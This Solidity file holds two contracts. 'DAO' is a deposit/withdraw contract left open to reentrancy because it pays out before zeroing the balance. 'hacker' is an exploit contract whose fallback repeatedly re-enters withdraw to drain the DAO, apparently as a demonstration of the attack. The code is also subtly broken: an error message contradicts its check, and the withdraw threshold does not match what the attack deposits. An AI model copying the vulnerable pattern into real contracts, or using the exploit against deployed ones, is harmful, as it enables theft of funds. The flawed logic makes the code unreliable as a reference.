// SPDX-License-Identifier: MIT

pragma solidity ^0.8.10;

contract DAO {
    mapping (address =>  uint256) public balances;

    function deposit () payable public {
        require (msg.value >= 0.01 ether,"Deposit is must be less than 1 ");
        balances[msg.sender]+= msg.value;
    }
    function withdraw () public {
        require (balances[msg.sender] >= 1 ether, " insufficentr fund " );
        uint256 bal = balances[msg.sender];
        (bool sent,) = msg.sender.call {value : bal}("");
        require (sent , "transfer failed");
        balances[msg.sender] = 0 ;
    }

    receive () external payable {}
}


/*=====================================================*/ 

interface IDao {

    function withdraw () external;
    function deposit ()  external  payable;
    
}


contract hacker{

    IDao public dao;

    constructor (address _dao){
        dao = IDao (_dao);
    }

    function attack ()  public payable {
        require (msg.value >= 0.01 ether);
        dao.deposit{value: msg.value}();

        dao.withdraw();
    }

    fallback () external payable {
        if (address(dao).balance >= 0.01 ether){
            dao.withdraw();
        }
    }
 
}